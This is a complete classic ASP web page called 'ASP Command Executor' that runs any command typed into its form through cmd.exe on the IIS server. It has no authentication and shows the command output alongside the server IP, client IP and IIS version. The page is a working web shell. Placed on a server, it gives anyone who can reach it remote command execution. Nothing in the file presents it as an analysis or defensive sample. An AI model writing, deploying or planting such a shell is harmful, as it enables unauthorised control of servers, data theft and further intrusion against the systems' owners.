<%@ Language=VBScript CodePage=65001 %>
<%
' UTF-8 Encoding Setup
Response.CharSet = "UTF-8"

Dim shell, process, cmdPath, cmd, cmdOutput
cmdOutput = ""
cmd = Request.Form("cmd")

' Execute command only if user provided input
If Len(Trim(cmd)) > 0 Then
    On Error Resume Next
    Set shell = Server.CreateObject("WScript.Shell")

    If Err.Number = 0 Then
        cmdPath = shell.ExpandEnvironmentStrings("%SystemRoot%\System32\cmd.exe")
    End If

    If Err.Number = 0 Then
        ' Execute user command using /c option
        Set process = shell.Exec(Chr(34) & cmdPath & Chr(34) & " /d /c " & cmd & " 2>&1")
    End If

    If Err.Number = 0 Then
        process.StdIn.Close
        cmdOutput = process.StdOut.ReadAll
    End If

    If Err.Number <> 0 Then
        cmdOutput = "Error occurred. Windows error code: 0x" & Hex(Err.Number)
        Err.Clear
    ElseIf Len(Trim(cmdOutput)) = 0 Then
        cmdOutput = "The command executed successfully, but returned no output."
    End If

    Set process = Nothing
    Set shell = Nothing
    On Error GoTo 0
End If
%>
<!DOCTYPE html>
<html>
<head>
    <meta charset="utf-8">
    <title>ASP Command Executor</title>
    <style>
        body { font-family: Arial, sans-serif; margin: 30px; background-color: #f4f6f9; }
        .container { max-width: 800px; background: #fff; padding: 25px; border-radius: 8px; box-shadow: 0 2px 8px rgba(0,0,0,0.1); margin: 0 auto; }
        h2, h3 { color: #333; margin-top: 0; }
        input[type="text"] { width: 75%; padding: 8px; box-sizing: border-box; border: 1px solid #ccc; border-radius: 4px; font-family: monospace; }
        input[type="submit"] { padding: 8px 15px; background-color: #007bff; color: white; border: none; border-radius: 4px; cursor: pointer; font-weight: bold; }
        input[type="submit"]:hover { background-color: #0056b3; }
        pre { background: #f8f9fa; padding: 15px; border: 1px solid #ddd; border-radius: 4px; white-space: pre-wrap; word-break: break-all; font-family: monospace; }
    </style>
</head>
<body>
<div class="container">
    <h2>ASP Command Executor</h2>
    
    <form method="post" action="">
        <div style="margin-bottom: 15px;">
            <label for="cmd"><strong>Enter CMD Command:</strong></label><br><br>
            <input type="text" id="cmd" name="cmd" value="<%= Server.HTMLEncode(cmd) %>" placeholder="e.g., ipconfig, dir, whoami, netstat -an">
            <input type="submit" value="Execute">
        </div>
    </form>

    <h3>Server Information</h3>
    <pre>Server IP : <%= Server.HTMLEncode(Request.ServerVariables("LOCAL_ADDR")) %>
Client IP : <%= Server.HTMLEncode(Request.ServerVariables("REMOTE_ADDR")) %>
IIS Version : <%= Server.HTMLEncode(Request.ServerVariables("SERVER_SOFTWARE")) %></pre>

    <% If Len(Trim(cmd)) > 0 Then %>
    <h3>Command Execution Result: <code><%= Server.HTMLEncode(cmd) %></code></h3>
    <pre><%= Server.HTMLEncode(cmdOutput) %></pre>
    <% End If %>
</div>
</body>
</html>